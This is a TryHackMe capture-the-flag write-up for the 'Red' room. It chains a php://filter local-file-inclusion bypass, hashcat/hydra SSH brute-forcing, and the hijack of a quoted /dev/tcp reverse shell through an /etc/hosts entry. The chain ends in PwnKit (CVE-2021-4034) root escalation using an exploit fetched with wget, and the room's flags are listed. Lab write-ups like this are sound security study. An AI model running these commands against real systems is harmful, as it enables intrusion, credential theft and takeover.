# Red — TryHackMe

**Room:** [Red](https://tryhackme.com/room/redisl33t)  
**Difficulty:** Easy  
**Status:** Done  
**Date:** 2026-12-24  
**Target:** `10.112.155.248`  
**Attacker tun0:** `192.168.132.73`

---

## Summary

Full chain: **LFI via PHP filter → read `/home/blue/.bash_history` and `.reminder` → generate password mutations with `hashcat --stdout` → brute-force blue via `hydra` → SSH (`-T` to avoid Red kicking) → append `redrules.thm` to append-only `/etc/hosts` → catch Red's reverse shell on port 9001 → SUID `pkexec` in `/home/red/.git` → PwnKit (CVE-2021-4034) → root**.

---

## 1. Enumeration

Scan:

```bash
nmap -sV 10.112.155.248
```

Open ports: `22/tcp (ssh)`, `80/tcp (http)`.

On port 80 — brochure site. The home page uses `index.php?page=home.html` — obvious LFI candidate.

---
## 2. LFI via PHP filter

Simple traversal like `?page=/etc/passwd` or `?page=../../../../../etc/passwd` does not work.

Read `index.php` source with a PHP filter:

```bash
curl -s "http://10.112.155.248/index.php?page=php://filter/convert.base64-encode/resource=index.php" | base64 -d
```

The source shows two protections:

```php
function sanitize_input($param) {
    $param1 = str_replace("../","",$param);
    $param2 = str_replace("./","",$param1);
    return $param2;
}

$page = $_GET['page'];
if (isset($page) && preg_match("/^[a-z]/", $page)) {
    $page = sanitize_input($page);
    readfile($page);
}
```

So the value must start with a lowercase letter, and `../` / `./` are stripped. The `php://` wrapper bypasses both.

Read `/etc/passwd`:

```bash
curl -s "http://10.112.155.248/index.php?page=php://filter/resource=/etc/passwd"
```

Users of interest: `blue`, `red`.

---

## 3. Blue credentials

Read blue's `.bash_history`:

```bash
curl -s "http://10.112.155.248/index.php?page=php://filter/resource=/home/blue/.bash_history"
```

It contains:

```
echo "Red rules"
cd
hashcat --stdout .reminder -r /usr/share/hashcat/rules/best64.rule > passlist.txt
cat passlist.txt
rm passlist.txt
sudo apt-get remove hashcat -y
```

Read `.reminder`:

```bash
curl -s "http://10.112.155.248/index.php?page=php://filter/resource=/home/blue/.reminder"
```

It contains the base password: `sup3r_p@s$w0rd!`.

Generate the mutation list and brute-force SSH:

```bash
echo 'sup3r_p@s$w0rd!' > .reminder
hashcat --stdout .reminder -r /usr/share/hashcat/rules/best64.rule > passlist.txt
hydra -l blue -P passlist.txt -t 4 ssh://10.112.155.248
```

Note: Red changes blue's password every minute, but it is always a mutation of `.reminder`. Keep the hydra command handy.

---

## 4. SSH as blue (and flag1)

Log in:

```bash
ssh -T blue@10.112.155.248
```

The `-T` flag avoids creating a pty, so Red's session-killing tricks do not work as easily.

Read `flag1`:

```bash
cat /home/blue/flag1
```

---

## 5. Catch Red's reverse shell

Check running processes:

```bash
ps aux --forest | grep red
```

You will see processes such as:

```
red ... bash -c nohup bash -i >& /dev/tcp/redrules.thm/9001 0>&1 &
```

So Red tries to connect to `redrules.thm:9001` every minute.

Check `/etc/hosts`:

```bash
cat /etc/hosts
```

It contains:

```
192.168.0.1 redrules.thm
```

`192.168.0.1` does not exist in this network, so Red's connections go nowhere.

Check permissions and attributes:

```bash
ls -la /etc/hosts
lsattr /etc/hosts
```

`lsattr` shows an append-only attribute (`-----a--------e-----`), so the file can only be appended to (`>>`), not edited.

Append your attacker IP for `redrules.thm`:

```bash
echo "192.168.132.73 redrules.thm" >> /etc/hosts
```

Because the last matching entry wins, `redrules.thm` now resolves to your IP.

Start a listener on the attacker machine:

```bash
rlwrap nc -lvnp 9001
```

Wait for the next Red process (every minute). You will get:

```
Connection received ...
```

Then you are in a shell as `red`.

Note: `/etc/hosts` is periodically reverted by Red. If the connection does not arrive, append your IP again and wait.

---

## 6. flag2 and SUID pkexec

In the red shell:

```bash
cat /home/red/flag2
ls -la /home/red/.git/
```

Inside `/home/red/.git/` there is a copy of `pkexec` with the SUID bit set:

```
-rwsr-xr-x 1 root root 31032 pkexec
```

The normal `/usr/bin/pkexec` has no SUID bit. So use the copy in `.git`.

Check the version:

```bash
/home/red/.git/pkexec --version
```

Version is `0.105` — vulnerable to **CVE-2021-4034 (PwnKit)**.

---

## 7. PwnKit (CVE-2021-4034) → root

Transfer the exploit to the target. Since the target has no internet access, serve it from the attacker machine:

```bash
python3 -m http.server 8000
```

On the target (red shell):

```bash
wget http://192.168.132.73:8000/CVE-2021-4034.py -O /tmp/pwn.py
```

Change the `pkexec` path in the exploit to the SUID copy:

```bash
sed -i 's#/usr/bin/pkexec#/home/red/.git/pkexec#g' /tmp/pwn.py
```

If the Python exploit fails to build its shared library on the target, compile `payload.so` on the attacker machine and transfer it as well, or use the C version from Packet Storm.

Run the exploit:

```bash
python3 /tmp/pwn.py
```

After getting root:

```bash
whoami
cat /root/flag3
```

---

## Flags

| Flag | Value |
|---|---|
| flag1 | `THM{YjtKeUcCTqTqgN4G2k3N4x2T}` |
| flag2 | `THM{Y0u_won't_mak3_IT_furTH3r_th@n_th1S}` |
| flag3 | `THM{GOOD_Game_Blue_GG}` |

![flag1](screenshots/Flag1.png)
![flag2](screenshots/Flag2.png)
![flag3](screenshots/Flag3.png)

---

## Key Takeaways

- LFI protections (`^[a-z]`, `../` stripping) bypassed via `php://filter`.
- `.bash_history` + `.reminder` leak the base password; `hashcat --stdout` + `best64.rule` generates mutations; `hydra` brute-forces SSH.
- Use `ssh -T` to avoid pty and Red's session-killing.
- Append-only `/etc/hosts` (`lsattr`, `>>`) allows overwriting `redrules.thm` to catch Red's reverse shell.
- SUID `pkexec` is hidden in `/home/red/.git/`; the system `/usr/bin/pkexec` has no SUID.
- CVE-2021-4034 (PwnKit) with the custom path gives root.
